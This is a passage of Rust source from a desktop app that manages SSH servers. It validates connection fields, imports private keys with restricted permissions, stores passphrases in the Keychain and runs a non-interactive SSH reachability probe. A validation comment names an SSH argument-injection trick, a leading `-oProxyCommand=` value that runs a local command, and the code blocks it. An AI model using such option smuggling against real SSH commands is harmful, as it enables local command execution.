//! Central VPS/server management (parallel to github_accounts / mcp).
//!
//! A managed server is defined once (label, host, port, user, auth method) and
//! its SSH private-key passphrase — if any — lives in the macOS Keychain
//! (consolidated store, map `servers`). SQLite never holds the passphrase; the
//! frontend only ever receives a `has_passphrase` boolean. Connection testing
//! runs SSH non-interactively (`BatchMode=yes` + `ConnectTimeout`) so it never
//! prompts and never leaks the secret through argv.

use crate::db::Db;
use crate::secrets;
use crate::procs::HideConsole;
use crate::runs::ssh_access::probe_agent::{self, AgentRef};
use super::vps_ssh_diagnosis::{agent_failure_code, classify_ssh_failure, failure_detail, save_test_result};
use serde::{Deserialize, Serialize};
use sqlx::Row;
use std::{
    fs,
    path::{Path, PathBuf},
    time::Duration,
};
use tauri::{AppHandle, State};
use uuid::Uuid;

/// Adding, changing, testing or mapping a server is refused while it is off
/// (`features::require`); listing, deleting and unmapping are not (no network,
/// and a key can still be removed).
pub const FEATURE: &str = "infra_access.vps";

// ---- Wire types ------------------------------------------------------------

/// Server summary for list/detail views. Never carries the passphrase VALUE —
/// only the derived `has_passphrase` flag.
#[derive(Debug, Serialize, Clone)]
pub struct VpsServer {
    pub id: String,
    pub label: String,
    pub host: String,
    pub port: i64,
    pub username: String,
    pub auth_method: String,              // 'agent' | 'key'
    pub private_key_path: Option<String>, // app-managed imported key path for key auth
    pub tags: Option<String>,
    pub status: Option<String>, // 'online' | 'offline' | 'unknown' | None
    pub last_checked_at: Option<String>,
    pub last_error_code: Option<String>, // why the last test failed (vps_ssh_diagnosis); None when ok
    pub last_error_detail: Option<String>, // redacted end of that test's ssh stderr
    pub has_passphrase: bool, // derived from Keychain, never the value
    pub created_at: String,
    pub protected: bool,
}

// No `Debug` derive: this payload holds a secret (`passphrase`), so we never
// want it accidentally rendered via `{:?}` in a log/error.
#[derive(Deserialize)]
pub struct CreateServerPayload {
    pub label: String,
    pub host: String,
    #[serde(default)]
    pub port: Option<i64>, // default 22 when None
    pub username: String,
    pub auth_method: String,
    #[serde(default)]
    pub private_key_path: Option<String>,
    #[serde(default)]
    pub private_key_source_path: Option<String>, // source file selected by the user; copied into app data
    #[serde(default)]
    pub tags: Option<String>,
    #[serde(default)]
    pub passphrase: Option<String>, // Some(v) → store in Keychain; None → skip
    pub protected: Option<bool>,
}

// No `Debug` derive: holds a secret (`passphrase`) — see CreateServerPayload.
#[derive(Deserialize)]
pub struct UpdateServerPayload {
    pub id: String,
    pub label: String,
    pub host: String,
    #[serde(default)]
    pub port: Option<i64>,
    pub username: String,
    pub auth_method: String,
    #[serde(default)]
    pub private_key_path: Option<String>,
    #[serde(default)]
    pub private_key_source_path: Option<String>, // source file selected by the user; copied into app data
    #[serde(default)]
    pub tags: Option<String>,
    #[serde(default)]
    pub passphrase: Option<String>, // None/"" → keep; Some(non-empty) → overwrite
    pub protected: Option<bool>,
}

/// Result of a server connection test: `code` says why it failed (`None` when ok) and
/// `detail` is the redacted end of ssh's stderr (see `vps_ssh_diagnosis`).
#[derive(Debug, Serialize)]
pub struct TestConnectionResult {
    pub ok: bool,
    pub message: String,
    pub code: Option<String>,
    pub detail: Option<String>,
}

// ---- Validation ------------------------------------------------------------

/// Validated, normalized fields ready for persistence.
#[derive(Debug)]
pub(crate) struct ValidatedFields {
    port: i64,
    auth_method: String,
    /// `Some(path)` only for auth_method == "key"; `None` when a selected
    /// source key will be imported after the server id exists, or for "agent".
    private_key_path: Option<String>,
}

const SERVER_KEYS_DIR: &str = "server-keys";

fn trimmed_optional(value: &Option<String>) -> Option<String> {
    value
        .as_ref()
        .map(|p| p.trim().to_string())
        .filter(|p| !p.is_empty())
}

/// Validate the fields BEFORE any DB write. Returns cleaned fields on success,
/// `Err(String)` otherwise (never writes the DB when it fails).
pub(crate) fn validate_payload(
    label: &str,
    host: &str,
    username: &str,
    port: Option<i64>,
    auth_method: &str,
    private_key_path: &Option<String>,
    private_key_source_path: &Option<String>,
) -> Result<ValidatedFields, String> {
    // label/host/username non-empty after trim.
    if label.trim().is_empty() {
        return Err("label cannot be empty".to_string());
    }
    if host.trim().is_empty() {
        return Err("host cannot be empty".to_string());
    }
    if username.trim().is_empty() {
        return Err("username cannot be empty".to_string());
    }
    // Both end up in ssh's argv as `<username>@<host>`: a leading `-` would be read as an
    // option (`-oProxyCommand=…` runs a local command), and `@` in the username would move
    // the split between user and host.
    if !ssh_word_ok(host.trim()) {
        return Err("host must not start with '-' or contain spaces or control characters".to_string());
    }
    if !ssh_word_ok(username.trim()) || username.contains('@') {
        return Err("username must not start with '-' or contain spaces, control characters or '@'".to_string());
    }

    // Port defaults to 22, must be 1..=65535.
    let port = port.unwrap_or(22);
    if !(1..=65535).contains(&port) {
        return Err(format!("port must be between 1 and 65535 (got {})", port));
    }

    // auth_method ∈ {agent, key}.
    match auth_method {
        "agent" => Ok(ValidatedFields {
            port,
            auth_method: auth_method.to_string(),
            private_key_path: None, // 'agent' ignores the key path → NULL
        }),
        "key" => {
            // 'key' requires either an already-stored key path or a
            // newly selected source key file to import.
            let path = trimmed_optional(private_key_path);
            match path {
                Some(p) => Ok(ValidatedFields {
                    port,
                    auth_method: auth_method.to_string(),
                    private_key_path: Some(p),
                }),
                None if trimmed_optional(private_key_source_path).is_some() => {
                    Ok(ValidatedFields {
                        port,
                        auth_method: auth_method.to_string(),
                        private_key_path: None,
                    })
                }
                None => Err("auth_method 'key' requires a private key file".to_string()),
            }
        }
        other => Err(format!(
            "auth_method must be 'agent' or 'key' (got '{}')",
            other
        )),
    }
}

pub(crate) fn ssh_word_ok(value: &str) -> bool {
    !value.starts_with('-') && !value.chars().any(|c| c.is_whitespace() || c.is_control())
}

fn set_private_permissions(path: &Path, mode: u32) {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(path, fs::Permissions::from_mode(mode));
    }
    #[cfg(not(unix))]
    {
        // Windows: owner-only ACL instead of the mode (Win32 ssh ignores a key `Users` can read).
        let _ = mode;
        if let Err(e) = crate::runs::ssh_access::owner_acl::restrict_to_owner(path) {
            tracing::warn!(event = "server_key_acl_failed", error = %e);
        }
    }
}

fn server_keys_root() -> Result<PathBuf, String> {
    let dir = crate::data_root::root_dir()
        .map_err(|e| format!("no app data dir: {e}"))?
        .join(SERVER_KEYS_DIR);
    fs::create_dir_all(&dir).map_err(|e| format!("Failed to create server key dir: {e}"))?;
    set_private_permissions(&dir, 0o700);
    Ok(dir)
}

/// Server ids are Puppeteer-generated UUIDs, but a settings backup carries its own and the key
/// folder is named after the id: anything but a plain id could point the folder (and its
/// `remove_dir_all`) outside the key root.
pub(crate) fn valid_server_id(id: &str) -> bool {
    (1..=64).contains(&id.len()) && id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
}

/// `<root>/<server_id>`; `None` for an id that is not a plain identifier.
fn server_key_dir_in(root: &Path, server_id: &str) -> Option<PathBuf> {
    valid_server_id(server_id).then(|| root.join(server_id))
}

fn server_key_dir(server_id: &str) -> Result<PathBuf, String> {
    let dir = server_key_dir_in(&server_keys_root()?, server_id)
        .ok_or_else(|| "invalid server id".to_string())?;
    fs::create_dir_all(&dir).map_err(|e| format!("Failed to create server key dir: {e}"))?;
    set_private_permissions(&dir, 0o700);
    Ok(dir)
}

fn sanitize_key_filename(raw: &str) -> String {
    let mut out = String::new();
    for ch in raw.trim().chars() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-') {
            out.push(ch);
        } else {
            out.push('_');
        }
    }
    let out = out.trim_matches('.').to_string();
    if out.is_empty() {
        "id_key".to_string()
    } else {
        out
    }
}

fn key_filename_from_source(source: &Path) -> String {
    source
        .file_name()
        .and_then(|name| name.to_str())
        .map(sanitize_key_filename)
        .filter(|name| !name.is_empty())
        .unwrap_or_else(|| "id_key".to_string())
}

fn import_private_key_file(
    server_id: &str,
    source_path: &str,
) -> Result<String, String> {
    let source_path = source_path.trim();
    if source_path.is_empty() {
        return Err("private key file is required".to_string());
    }

    let source = PathBuf::from(source_path);
    let meta =
        fs::metadata(&source).map_err(|e| format!("Private key file cannot be read: {e}"))?;
    if !meta.is_file() {
        return Err("Private key selection must be a file".to_string());
    }

    let dir = server_key_dir(server_id)?;
    let file_name = format!("{}-{}", Uuid::new_v4(), key_filename_from_source(&source));
    let dest = dir.join(file_name);
    fs::copy(&source, &dest).map_err(|e| format!("Failed to import private key file: {e}"))?;
    set_private_permissions(&dest, 0o600);
    Ok(dest.to_string_lossy().into_owned())
}

/// Whether `path` is a private key Puppeteer copied into its own key store (as opposed to a user path
/// such as `~/.ssh/id_ed25519`, which is portable as a plain path).
pub(crate) fn is_managed_key_path(_app: &AppHandle, path: &str) -> bool {
    crate::data_root::root_dir()
        .map(|dir| Path::new(path).starts_with(dir.join(SERVER_KEYS_DIR)))
        .unwrap_or(false)
}

/// Write a private key restored from a settings backup into the server's managed key dir,
/// replacing any key imported earlier. Returns the new key path.
pub(crate) fn restore_managed_key(
    _app: &AppHandle,
    server_id: &str,
    file_name: &str,
    data: &[u8],
) -> Result<String, String> {
    let dir = server_key_dir(server_id)?;
    let dest = dir.join(format!("{}-{}", Uuid::new_v4(), sanitize_key_filename(file_name)));
    fs::write(&dest, data).map_err(|e| format!("Failed to restore private key file: {e}"))?;
    set_private_permissions(&dest, 0o600);
    let dest = dest.to_string_lossy().into_owned();
    prune_imported_private_keys(server_id, &dest);
    Ok(dest)
}

pub(crate) fn server_key_dir_path(server_id: &str) -> Option<PathBuf> {
    crate::data_root::root_dir()
        .ok()
        .and_then(|dir| server_key_dir_in(&dir.join(SERVER_KEYS_DIR), server_id))
}

fn remove_imported_private_keys(server_id: &str) {
    if let Some(dir) = server_key_dir_path(server_id) {
        let _ = fs::remove_dir_all(dir);
    }
}

fn prune_imported_private_keys(server_id: &str, keep_path: &str) {
    let Some(dir) = server_key_dir_path(server_id) else {
        return;
    };
    let keep = PathBuf::from(keep_path);
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        if path != keep {
            let _ = fs::remove_file(path);
        }
    }
}

// ---- Row mapping -----------------------------------------------------------

const SELECT_COLS: &str = "id, label, host, port, username, auth_method, private_key_path, \
     tags, status, last_checked_at, last_error_code, last_error_detail, created_at, protected";
const PROJECT_SERVER_SELECT_COLS: &str = "servers.id, servers.label, servers.host, servers.port, \
     servers.username, servers.auth_method, servers.private_key_path, servers.tags, servers.status, \
     servers.last_checked_at, servers.last_error_code, servers.last_error_detail, servers.created_at, \
     servers.protected";

fn row_to_server(row: &sqlx::sqlite::SqliteRow) -> VpsServer {
    let id: String = row.get("id");
    let has_passphrase = secrets::has_server_secret(&id);
    VpsServer {
        label: row.get("label"),
        host: row.get("host"),
        port: row.get("port"),
        username: row.get("username"),
        auth_method: row.get("auth_method"),
        private_key_path: row.get("private_key_path"),
        tags: row.get("tags"),
        status: row.get("status"),
        last_checked_at: row.get("last_checked_at"),
        last_error_code: row.get("last_error_code"),
        last_error_detail: row.get("last_error_detail"),
        has_passphrase,
        created_at: row.get("created_at"),
        protected: row.get("protected"),
        id,
    }
}

/// A live server by id; one in the Trash is "not found" (no test, no edit).
pub(crate) async fn fetch_server(db: &Db, id: &str) -> Result<VpsServer, String> {
    let row = sqlx::query(&format!(
        "SELECT {} FROM servers WHERE id = ? AND deleted_at IS NULL",
        SELECT_COLS
    ))
    .bind(id)
    .fetch_one(db)
    .await
    .map_err(|e| format!("Server not found: {}", e))?;
    Ok(row_to_server(&row))
}

// ---- CRUD commands ---------------------------------------------------------

#[tauri::command]
pub async fn list_vps_servers(db: State<'_, Db>) -> Result<Vec<VpsServer>, String> {
    list_servers(db.inner()).await
}

/// Every server not in the Trash, by label.
pub(crate) async fn list_servers(db: &Db) -> Result<Vec<VpsServer>, String> {
    let rows = sqlx::query(&format!(
        "SELECT {} FROM servers WHERE deleted_at IS NULL ORDER BY label",
        SELECT_COLS
    ))
    .fetch_all(db)
    .await
    .map_err(|e| e.to_string())?;
    Ok(rows.iter().map(row_to_server).collect())
}

#[tauri::command]
pub async fn create_vps_server(
    db: State<'_, Db>,
    payload: CreateServerPayload,
) -> Result<VpsServer, String> {
    crate::features::require(db.inner(), FEATURE).await?;
    // Validate BEFORE any DB write.
    let fields = validate_payload(
        &payload.label,
        &payload.host,
        &payload.username,
        payload.port,
        &payload.auth_method,
        &payload.private_key_path,
        &payload.private_key_source_path,
    )?;

    let id = Uuid::new_v4().to_string();
    let now = chrono::Utc::now().to_rfc3339();
    let imported_private_key_path = if fields.auth_method == "key" {
        if let Some(source_path) = trimmed_optional(&payload.private_key_source_path) {
            Some(import_private_key_file(&id, &source_path)?)
        } else {
            fields.private_key_path.clone()
        }
    } else {
        None
    };

    let insert_result = sqlx::query(
        "INSERT INTO servers (id, label, host, port, username, auth_method, private_key_path, \
         tags, status, last_checked_at, created_at, protected) \
         VALUES (?, ?, ?, ?, ?, ?, ?, ?, NULL, NULL, ?, ?)",
    )
    .bind(&id)
    .bind(payload.label.trim())
    .bind(payload.host.trim())
    .bind(fields.port)
    .bind(payload.username.trim())
    .bind(&fields.auth_method)
    .bind(&imported_private_key_path)
    .bind(&payload.tags)
    .bind(&now)
    .bind(payload.protected.unwrap_or(false))
    .execute(db.inner())
    .await;
    if let Err(e) = insert_result {
        if imported_private_key_path.is_some() {
            remove_imported_private_keys(&id);
        }
        return Err(e.to_string());
    }

    if let Some(path) = imported_private_key_path.as_deref() {
        prune_imported_private_keys(&id, path);
    }

    // Store the passphrase only when a non-empty one is supplied.
    if let Some(pass) = payload.passphrase.as_ref().filter(|p| !p.is_empty()) {
        secrets::set_server_secret(&id, pass)
            .map_err(|e| format!("Failed to store passphrase: {}", e))?;
    }

    fetch_server(db.inner(), &id).await
}

#[tauri::command]
pub async fn update_vps_server(
    db: State<'_, Db>,
    payload: UpdateServerPayload,
) -> Result<VpsServer, String> {
    update_server(db.inner(), payload).await
}

pub(crate) async fn update_server(db: &Db, payload: UpdateServerPayload) -> Result<VpsServer, String> {
    crate::features::require(db, FEATURE).await?;
    // Ensure the server exists and keep its existing key path as the default
    // when the user edits other fields without selecting a replacement key.
    let existing = sqlx::query(
        "SELECT host, port, username, auth_method, private_key_path FROM servers WHERE id = ? AND deleted_at IS NULL",
    )
    .bind(&payload.id)
    .fetch_one(db)
    .await
    .map_err(|e| format!("Server not found: {}", e))?;
    let existing_private_key_path: Option<String> = existing.get("private_key_path");
    let effective_private_key_path = trimmed_optional(&payload.private_key_path)
        .or_else(|| trimmed_optional(&existing_private_key_path));

    // Validate BEFORE any DB write.
    let fields = validate_payload(
        &payload.label,
        &payload.host,
        &payload.username,
        payload.port,
        &payload.auth_method,
        &effective_private_key_path,
        &payload.private_key_source_path,
    )?;
    let imported_private_key_path = if fields.auth_method == "key" {
        if let Some(source_path) = trimmed_optional(&payload.private_key_source_path) {
            Some(import_private_key_file(&payload.id, &source_path)?)
        } else {
            fields.private_key_path.clone()
        }
    } else {
        None
    };

    // The stored result and failure reason (and the fix the UI builds from host / port / user)
    // only hold for the target that was tested: a new target is "not checked yet", as when added.
    let retarget = existing.get::<String, _>("host") != payload.host.trim()
        || existing.get::<i64, _>("port") != fields.port
        || existing.get::<String, _>("username") != payload.username.trim()
        || existing.get::<String, _>("auth_method") != fields.auth_method
        || existing_private_key_path != imported_private_key_path
        || trimmed_optional(&payload.private_key_source_path).is_some();

    sqlx::query(
        "UPDATE servers SET label = ?, host = ?, port = ?, username = ?, auth_method = ?, \
         private_key_path = ?, tags = ?, protected = COALESCE(?, protected), \
         status = CASE WHEN ? THEN NULL ELSE status END, \
         last_checked_at = CASE WHEN ? THEN NULL ELSE last_checked_at END, \
         last_error_code = CASE WHEN ? THEN NULL ELSE last_error_code END, \
         last_error_detail = CASE WHEN ? THEN NULL ELSE last_error_detail END \
         WHERE id = ? AND deleted_at IS NULL",
    )
    .bind(payload.label.trim())
    .bind(payload.host.trim())
    .bind(fields.port)
    .bind(payload.username.trim())
    .bind(&fields.auth_method)
    .bind(&imported_private_key_path)
    .bind(&payload.tags)
    .bind(payload.protected)
    .bind(retarget)
    .bind(retarget)
    .bind(retarget)
    .bind(retarget)
    .bind(&payload.id)
    .execute(db)
    .await
    .map_err(|e| e.to_string())?;

    if let Some(path) = imported_private_key_path.as_deref() {
        if trimmed_optional(&payload.private_key_source_path).is_some() {
            prune_imported_private_keys(&payload.id, path);
        }
    } else if fields.auth_method == "agent" {
        remove_imported_private_keys(&payload.id);
    }

    // A new non-empty passphrase overwrites; None/"" keeps the
    // stored value untouched.
    if let Some(pass) = payload.passphrase.as_ref().filter(|p| !p.is_empty()) {
        secrets::set_server_secret(&payload.id, pass)
            .map_err(|e| format!("Failed to store passphrase: {}", e))?;
    }

    fetch_server(db, &payload.id).await
}

/// Moves the server to the Trash. Its project links, passphrase and key
/// folder stay until it is deleted for good ([`hard_delete_server`]). Refused
/// while a run uses it, or after an impact preview with a stale fingerprint
/// (see `infra_delete`).
#[tauri::command]
pub async fn delete_vps_server(
    app: AppHandle,
    db: State<'_, Db>,
    registry: State<'_, crate::runs::RunRegistry>,
    id: String,
    expected_fingerprint: Option<String>,
) -> Result<(), String> {
    use super::infra_delete::{apply_delete, live_run_ids, Target};
    let live = live_run_ids(registry.inner()).await;
    let done = apply_delete(db.inner(), Target::Vps, &id, &live, expected_fingerprint.as_deref()).await?;
    if done.found {
        crate::trash_kinds::vps_server::changed(&app);
        crate::commands::trash::emit_changed(&app);
        crate::impact::notify_applied(&app, crate::impact::Origin::Desktop, &done.plan);
        // The Servers list has no list event that would ask for it (unlike accounts).
        crate::config_health::request_scan(&app, "infra_delete");
    }
    Ok(())
}

/// Deletes a server for good: the row, its project links and its `vps_run` log
/// first, then the passphrase and the managed key folder, so a failed DB delete
/// never leaves a row without its secret. Returns the key folder if it could not
/// be removed.
pub(crate) async fn hard_delete_server(db: &Db, id: &str) -> Result<Vec<String>, String> {
    let mut tx = db.begin().await.map_err(|e| e.to_string())?;
    // Guarded in the tx: an Undo or Restore landing after the caller's Trash
    // check must not purge a live server.
    let deleted = sqlx::query("DELETE FROM servers WHERE id = ? AND deleted_at IS NOT NULL")
        .bind(id)
        .execute(&mut *tx)
        .await
        .map_err(|e| e.to_string())?
        .rows_affected();
    if deleted == 0 {
        return Err(crate::trash_kinds::shared::NOT_IN_TRASH.to_string());
    }
    sqlx::query("DELETE FROM project_servers WHERE server_id = ?")
        .bind(id)
        .execute(&mut *tx)
        .await
        .map_err(|e| e.to_string())?;
    sqlx::query("DELETE FROM server_commands WHERE server_id = ?")
        .bind(id)
        .execute(&mut *tx)
        .await
        .map_err(|e| e.to_string())?;
    tx.commit().await.map_err(|e| e.to_string())?;
    if let Err(e) = secrets::delete_server_secret(id) {
        tracing::warn!(event = "server_secret_delete_failed", server_id = %id, error = %e);
    }
    let mut leftovers = Vec::new();
    if let Some(dir) = server_key_dir_path(id).filter(|dir| dir.exists()) {
        if fs::remove_dir_all(&dir).is_err() {
            leftovers.push(dir.to_string_lossy().into_owned());
        }
    }
    Ok(leftovers)
}

// ---- Test connection -------------------------------------------------------

/// Overall wrapper timeout. ConnectTimeout=10 governs the TCP/SSH connect; the
/// extra headroom covers process spawn + auth so a dead host never hangs the UI.
const SSH_TIMEOUT: Duration = Duration::from_secs(12);

/// Run SSH non-interactively and report reachability.
///
/// Command: `ssh -o BatchMode=yes -o ConnectTimeout=10 -o
/// StrictHostKeyChecking=accept-new -p <port> [-i <key>] -- <user>@<host> echo
/// puppeteer-ok`. `ok` requires exit 0 AND stdout containing `puppeteer-ok`. The result
/// (`online`/`offline`), `last_checked_at` and why it failed (code + redacted stderr
/// end, cleared when ok) are written back to the row. Never logs the passphrase or
/// raw ssh stdout.
///
/// A key with a stored passphrase is first loaded into a temporary ssh-agent
/// the way a run loads it (`probe_agent::load_key`), so the probe tests the
/// same auth a run uses; a failed load answers with its own reason. Cap: 12 s,
/// plus up to 35 s of key loading on macOS / Linux; on Windows each `ssh-add`
/// into the agent service is cut at 30 s instead.
#[tauri::command]
pub async fn test_vps_connection(
    app: AppHandle,
    db: State<'_, Db>,
    id: String,
) -> Result<TestConnectionResult, String> {
    crate::features::require(db.inner(), FEATURE).await?;
    let server = fetch_server(db.inner(), &id).await?;

    let result = run_ssh_probe(&app, db.inner(), &server).await;
    Ok(save_test_result(db.inner(), &server, result).await)
}

/// The key to load into a temporary ssh-agent before the probe: key auth with a
/// stored passphrase and a key path. Otherwise none, and ssh runs as before.
fn probe_key_path(server: &VpsServer) -> Option<&str> {
    if server.auth_method != "key" || !server.has_passphrase {
        return None;
    }
    server.private_key_path.as_deref().filter(|p| !p.is_empty())
}

/// The probe's ssh command. `agent` points ssh at the agent holding the loaded key.
fn probe_command(server: &VpsServer, agent: Option<&AgentRef>) -> tokio::process::Command {
    let mut cmd = tokio::process::Command::new("ssh");
    cmd.hide_console();
    cmd.arg("-o")
        .arg("BatchMode=yes")
        .arg("-o")
        .arg("ConnectTimeout=10")
        .arg("-o")
        .arg("StrictHostKeyChecking=accept-new")
        .arg("-p")
        .arg(server.port.to_string());
    match agent {
        Some(AgentRef::Sock(sock)) => {
            // An `IdentityAgent` in the user's ssh config would beat the env alone;
            // the command line wins over config files, as a run's own config pins it.
            cmd.env("SSH_AUTH_SOCK", sock).arg("-o").arg("IdentityAgent=SSH_AUTH_SOCK");
        }
        Some(AgentRef::Pipe(pipe)) => {
            cmd.arg("-o").arg(format!("IdentityAgent={pipe}"));
        }
        None => {}
    }
    // Only pass an identity file for key auth (agent auth relies on ssh-agent).
    if server.auth_method == "key" {
        if let Some(path) = server.private_key_path.as_ref().filter(|p| !p.is_empty()) {
            cmd.arg("-i").arg(path);
        }
    }
    // `--` ends ssh's options, so a stored username can never be read as one.
    cmd.arg("--")
        .arg(format!("{}@{}", server.username, server.host))
        .arg("echo")
        .arg("puppeteer-ok");
    cmd.stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        // A timed-out probe drops the `output()` future: the ssh process must die with it.
        .kill_on_drop(true);
    cmd
}

/// Spawn the non-interactive SSH probe under a hard timeout. Returns a concise
/// `TestConnectionResult`: the message never holds raw output; `detail` holds only
/// ssh's stderr, redacted and cut, so no server stdout can leak here.
pub(crate) async fn run_ssh_probe(app: &AppHandle, db: &Db, server: &VpsServer) -> TestConnectionResult {
    // Held until ssh exits: dropping it kills the temporary agent / releases the key.
    let loaded = match probe_key_path(server) {
        None => None,
        Some(key) => match probe_agent::load_key(app, db, server, key).await {
            Ok(agent) => Some(agent),
            Err(e) => return TestConnectionResult::failed(e.message(), agent_failure_code(&e), None),
        },
    };
    let mut cmd = probe_command(server, loaded.as_ref().map(|a| &a.agent));

    let output = match tokio::time::timeout(SSH_TIMEOUT, cmd.output()).await {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => {
            let code = classify_ssh_failure(None, "", false, Some(e.kind()));
            return TestConnectionResult::failed(format!("Failed to run ssh: {}", e), code, None);
        }
        Err(_) => {
            let code = classify_ssh_failure(None, "", true, None);
            return TestConnectionResult::failed(format!("Timed out after {}s", SSH_TIMEOUT.as_secs()), code, None);
        }
    };

    let stdout = String::from_utf8_lossy(&output.stdout);
    if output.status.success() && stdout.contains("puppeteer-ok") {
        TestConnectionResult::passed()
    } else {
        // Only stderr explains the failure: stdout is the server's and never leaves here.
        let stderr = String::from_utf8_lossy(&output.stderr);
        let code = classify_ssh_failure(output.status.code(), &stderr, false, None);
        TestConnectionResult::failed("Connection failed or host unreachable", code, failure_detail(&stderr))
    }
}

// ---- Per-project assignment ------------------------------------------------
//
// Maps a managed server to a project under a deployment role. Mirrors the
// `project_mcp_servers` precedent. It never carries the passphrase VALUE —
// only the derived `has_passphrase` flag, exactly like `VpsServer`.

/// A server mapped to a project, carrying the full server summary plus the
/// deployment `role`. Never includes the passphrase — only
/// `has_passphrase`.
#[derive(Debug, Serialize, Clone)]
pub struct ProjectServer {
    pub id: String,
    pub label: String,
    pub host: String,
    pub port: i64,
    pub username: String,
    pub auth_method: String,
    pub private_key_path: Option<String>,
    pub tags: Option<String>,
    pub status: Option<String>,
    pub last_checked_at: Option<String>,
    pub last_error_code: Option<String>,
    pub last_error_detail: Option<String>,
    pub has_passphrase: bool,
    pub created_at: String,
    pub protected: bool,
    pub role: String,
}

fn row_to_project_server(row: &sqlx::sqlite::SqliteRow) -> ProjectServer {
    let id: String = row.get("id");
    let has_passphrase = secrets::has_server_secret(&id);
    ProjectServer {
        label: row.get("label"),
        host: row.get("host"),
        port: row.get("port"),
        username: row.get("username"),
        auth_method: row.get("auth_method"),
        private_key_path: row.get("private_key_path"),
        tags: row.get("tags"),
        status: row.get("status"),
        last_checked_at: row.get("last_checked_at"),
        last_error_code: row.get("last_error_code"),
        last_error_detail: row.get("last_error_detail"),
        has_passphrase,
        created_at: row.get("created_at"),
        protected: row.get("protected"),
        role: row.get("role"),
        id,
    }
}

/// List every server mapped to `project_id`. JOIN
/// `project_servers` × `servers`, ordered by role then label. A server mapped
/// under two roles yields two rows. Empty project → `[]` (no error).
#[tauri::command]
pub async fn list_project_servers(
    db: State<'_, Db>,
    project_id: String,
) -> Result<Vec<ProjectServer>, String> {
    project_servers_of(db.inner(), &project_id).await
}

/// The project's servers not in the Trash (their links stay until a purge).
async fn project_servers_of(db: &Db, project_id: &str) -> Result<Vec<ProjectServer>, String> {
    let rows = sqlx::query(&format!(
        "SELECT {}, ps.role AS role FROM project_servers ps \
         JOIN servers ON servers.id = ps.server_id \
         WHERE ps.project_id = ? AND servers.deleted_at IS NULL ORDER BY ps.role, servers.label",
        PROJECT_SERVER_SELECT_COLS
    ))
    .bind(project_id)
    .fetch_all(db)
    .await
    .map_err(|e| e.to_string())?;
    Ok(rows.iter().map(row_to_project_server).collect())
}

/// A Project that has a server switched on (V3-52): the reverse of `list_project_servers`.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct ServerProject {
    pub id: String,
    pub name: String,
    pub path: String,
    pub color: Option<String>,
    pub icon: Option<String>,
    /// Every role the server has in this project, A-Z (a project shows once, not once per role).
    pub roles: Vec<String>,
}

async fn server_projects(db: &Db, server_id: &str) -> Result<Vec<ServerProject>, String> {
    let rows = sqlx::query(
        "SELECT p.id, p.name, p.path, p.color, p.icon, GROUP_CONCAT(ps.role, char(10)) AS roles \
         FROM project_servers ps JOIN projects p ON p.id = ps.project_id \
         WHERE ps.server_id = ? AND p.deleted_at IS NULL \
         GROUP BY p.id ORDER BY p.position, p.name",
    )
    .bind(server_id)
    .fetch_all(db)
    .await
    .map_err(|e| e.to_string())?;
    Ok(rows
        .iter()
        .map(|row| {
            let joined: String = row.get("roles");
            let mut roles: Vec<String> = joined.split('\n').map(str::to_string).collect();
            roles.sort();
            ServerProject {
                id: row.get("id"),
                name: row.get("name"),
                path: row.get("path"),
                color: row.get("color"),
                icon: row.get("icon"),
                roles,
            }
        })
        .collect())
}

/// V3-52: the live Projects that have `server_id` switched on (Trash excluded), for the
/// server's detail. Read-only. No project → `[]`.
#[tauri::command]
pub async fn list_server_projects(
    db: State<'_, Db>,
    server_id: String,
) -> Result<Vec<ServerProject>, String> {
    server_projects(db.inner(), &server_id).await
}

/// Map a server to a project under a role.
/// Role is trimmed; empty → `'production'`. Idempotent via
/// `INSERT OR IGNORE` on the (project, server, role) PK. The FK guarantees
/// both ids exist — a violation returns `Err`, never panics.
#[tauri::command]
pub async fn map_server_to_project(
    db: State<'_, Db>,
    project_id: String,
    server_id: String,
    role: String,
) -> Result<(), String> {
    map_server_role(db.inner(), &project_id, &server_id, &role).await
}

pub(crate) async fn map_server_role(db: &Db, project_id: &str, server_id: &str, role: &str) -> Result<(), String> {
    crate::features::require(db, FEATURE).await?;
    require_live_server(db, server_id).await?;
    require_live_project(db, project_id).await?;
    let role = role.trim();
    let role = if role.is_empty() { "production" } else { role };
    let now = chrono::Utc::now().to_rfc3339();
    sqlx::query(
        "INSERT OR IGNORE INTO project_servers (project_id, server_id, role, created_at) \
         VALUES (?, ?, ?, ?)",
    )
    .bind(project_id)
    .bind(server_id)
    .bind(role)
    .bind(&now)
    .execute(db)
    .await
    .map_err(|e| e.to_string())?;
    Ok(())
}

/// The project page's simple on/off: on maps the server under the default role,
/// off drops every role mapping it has for the project.
pub async fn set_project_server_enabled(
    db: &Db,
    project_id: &str,
    server_id: &str,
    enabled: bool,
) -> Result<(), String> {
    require_live_server(db, server_id).await?;
    if enabled {
        crate::features::require(db, FEATURE).await?;
        require_live_project(db, project_id).await?;
        sqlx::query(
            "INSERT OR IGNORE INTO project_servers (project_id, server_id, role, created_at) \
             VALUES (?, ?, 'production', ?)",
        )
        .bind(project_id)
        .bind(server_id)
        .bind(chrono::Utc::now().to_rfc3339())
        .execute(db)
        .await
        .map_err(|e| e.to_string())?;
    } else {
        sqlx::query("DELETE FROM project_servers WHERE project_id = ? AND server_id = ?")
            .bind(project_id)
            .bind(server_id)
            .execute(db)
            .await
            .map_err(|e| e.to_string())?;
    }
    Ok(())
}

/// A server in the Trash takes no new or dropped project link, so a restore
/// brings back exactly the links it had.
pub(crate) async fn require_live_server(db: &Db, id: &str) -> Result<(), String> {
    sqlx::query("SELECT 1 FROM servers WHERE id = ? AND deleted_at IS NULL")
        .bind(id)
        .fetch_optional(db)
        .await
        .map_err(|e| e.to_string())?
        .map(|_| ())
        .ok_or_else(|| "Server not found".to_string())
}

/// A Project in the Trash takes no new server link: the FK only proves the row
/// exists, and a link written now would stay hidden and come back on restore.
pub(crate) async fn require_live_project(db: &Db, id: &str) -> Result<(), String> {
    sqlx::query("SELECT 1 FROM projects WHERE id = ? AND deleted_at IS NULL")
        .bind(id)
        .fetch_optional(db)
        .await
        .map_err(|e| e.to_string())?
